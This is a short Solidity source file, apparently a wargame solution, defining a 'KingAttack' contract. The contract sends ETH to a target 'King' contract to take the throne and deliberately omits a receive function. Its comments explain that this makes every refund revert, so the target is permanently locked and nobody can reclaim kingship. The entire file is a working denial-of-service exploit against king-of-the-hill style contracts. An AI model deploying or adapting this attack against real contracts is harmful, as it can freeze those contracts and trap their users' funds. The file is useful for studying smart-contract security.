// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract KingAttack {
    // become king by sending enough eth
    function claimKingship(address payable _king) public payable {
        (bool sent,) = _king.call{value: msg.value}("");
        require(sent, "failed to claim kingship");
    }

    // no receive function = any transfer to us will revert
    // this means nobody can ever reclaim the throne because
    // King.receive() tries to transfer to us and it fails
}
